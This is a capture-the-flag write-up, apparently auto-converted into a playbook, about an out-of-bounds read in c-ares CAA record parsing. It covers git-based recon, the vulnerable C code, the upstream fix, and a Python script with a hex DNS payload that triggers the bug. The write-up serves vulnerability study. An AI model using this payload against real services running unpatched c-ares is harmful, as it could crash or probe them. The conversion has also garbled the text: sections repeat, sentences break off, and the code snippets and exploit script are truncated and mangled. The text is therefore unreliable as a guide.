# VULN#003 — DNS response inspection service (c-ares CAA OOB read)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5F795A8A3CDA56E8`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/vuln-research/vuln003-cares.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/vuln-research/vuln003-cares.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

The provided source is *unmodified* upstream c-ares pinned to the commit that first introduced CAA record parsing (89e9eeb, fuzz harness for CAA; parent f5b4c085 added the parser itself — both 2020-09-26). Send a CAA answer RR with RDLENGTH = 0 at the end of the packet and ares_parse_caa_reply() reads 2 bytes past the end of the response buffer (OSS-Fuzz issue 26012, fixed upstream two days later by 4d6975b3). The scoring service detects the over-read (ASAN-style) and awards the flag. Lesson: in this series an *empty* diff against upstream is the finding. The tree is pinned to a pre-fix commit, so git log on the newest files hands you the vulnerability.

## Concept

The provided source is *unmodified* upstream c-ares pinned to the commit that first introduced CAA record parsing (89e9eeb, fuzz harness for CAA; parent f5b4c085 added the parser itself — both 2020-09-26). Send a CAA answer RR with RDLENGTH = 0 at the end of the packet and ares_parse_caa_reply() reads 2 bytes past the end of the response buffer (OSS-Fuzz issue 26012, fixed upstream two days later by 4d6975b3). The scoring service detects the over-read (ASAN-style) and awards the flag. Lesson: in this series an *empty* diff against upstream is the finding. The tree is pinned to a pre-fix commit, so git log on the newest files hands you the vulnerability.

## Objective

Reproduce the documented solution for VULN#003 — DNS response inspection service (c-ares CAA OOB read) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Recon — the source tree is pristine, and that's the hint
- 1. Recon — the source tree is pristine, and that's the hint (command 2)
- 2. The bug
- Why it dead-ends there (don't burn hours escalating it)

## Tools

python, strings, file, git

## Phases

### exploitation: 1. Recon — the source tree is pristine, and that's the hint

c-ares-src.tar.gz says ARES_VERSION_STR "1.16.1", but it uses the src/lib layout and contains src/lib/ares_parse_caa_reply.c, which does not exist in the 1.16.1 release tarball (CAA parsing shipped in 1.17.0). So it is a git snapshot of master, not a release. Diffing the whole tree against upstream git identifies the commit exactly: Zero differences apart from the stripped test/ directory (and travis/test.sh), so nothing was injected — the bug is a real upstream bug, and the two newest commits i

```bash
git clone https://github.com/c-ares/c-ares.git
git -C c-ares log --oneline --until=2020-09-27 -3
89e9eeb fuzz CAA parsing (#363)
f5b4c08 Allow parsing of CAA Resource Record (#360)
05eb0c1 docs: remove the html and pdf make targets

git -C c-ares checkout 89e9eeb
diff -ru c-ares extracted/
Only in c-ares: test
```

### exploitation: 1. Recon — the source tree is pristine, and that's the hint (command 2)

c-ares-src.tar.gz says ARES_VERSION_STR "1.16.1", but it uses the src/lib layout and contains src/lib/ares_parse_caa_reply.c, which does not exist in the 1.16.1 release tarball (CAA parsing shipped in 1.17.0). So it is a git snapshot of master, not a release. Diffing the whole tree against upstream git identifies the commit exactly: Zero differences apart from the stripped test/ directory (and travis/test.sh), so nothing was injected — the bug is a real upstream bug, and the two newest commits i

```bash
git log --reverse --oneline origin/main -- src/lib/ares_parse_caa_reply.c
f5b4c08 Allow parsing of CAA Resource Record (#360)
4d6975b Fix OSSFuzz reported issue in CAA reply parsing      <-- the fix we are missing
```

### analysis: 2. The bug

src/lib/ares_parse_caa_reply.c. rr_len is attacker-controlled RDLENGTH. The only bounds check before the rdata is touched is an *upper* bound: There is no *lower* bound on rr_len, and the two reads are unconditional. With rr_len == 0 and the record placed at the very end of the packet, strptr points at abuf + alen, so both reads are out of bounds of the response buffer — the use-of-uninitialized-value / heap over-read that OSS-Fuzz reported (issue 26012). Upstream fix (4d6975b):

Documented artifact:
caa_last = caa_curr;
-
-  caa_curr->critical = (int)*strptr++;
+  if (rr_len critical = (int)*strptr++;
   caa_curr->plength = (int)*strptr++;

**Expected:** rr_len = DNS_RR_LEN (aptr);
aptr += RRFIXEDSZ;
if (aptr + rr_len > abuf + alen)      /* passes trivially for rr_len == 0 */
  { status = ARES_EBADRESP; break; }
...
strptr = aptr;
caa_curr->critical = (int)*strptr++;  /* read rdata[0] */
caa_curr->plength  = (int)*strptr++;  /* read rdata[1] */

### privilege_escalation: Why it dead-ends there (don't burn hours escalating it)

After the two OOB reads the parser immediately bails: plength comes from an unsigned char (>= 0), and the next check is always true for rr_len == 0 → ARES_EBADRESP, list freed, return. The subsequent plength/length arithmetic is sound (2 + plength + length == rr_len exactly), so there is no OOB write and no leak path — pure read-OOB / uninit trigger (ASAN-detectable), not a control-flow bug. The scoring service only needs the trigger.

```c
if (caa_curr->plength plength >= rr_len - 2)   /* rr_len - 2 == -2 */
```

**Expected:** return.

### exploitation: 4. Exploit

Payload hex: Result:

```python
#!/usr/bin/env python3
# VULN#003 - c-ares ares_parse_caa_reply() OOB read (missing rr_len HHHHHH', 0x1234, 0x8180, 1, 1, 0, 0)   # QDCOUNT=1, ANCOUNT=1
pkt += name(qname) + struct.pack('>HH', 257, 1)             # question: QTYPE=CAA(257), IN
pkt += name(qname) + struct.pack('>HHIH', 257, 1, 60, 0)    # CAA answer, RDLENGTH=0  I', len(pkt)) + pkt)                # 4-byte BE length framing
s.shutdown(socket.SHUT_WR)
print(s.recv(4096).decode(errors='replace'))
```

**Expected:** 123481800001000100000000076578616d706c6503636f6d0001010001076578616d706c6503636f6d00010100010000003c0000

### exploitation: 4. Exploit (command 2)

Payload hex: Result:

Documented artifact:
status: confirmed
FLAG: <REDACTED_FLAG>

**Expected:** 123481800001000100000000076578616d706c6503636f6d0001010001076578616d706c6503636f6d00010100010000003c0000

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/vuln-research/vuln003-cares.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/vuln-research/vuln003-cares.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
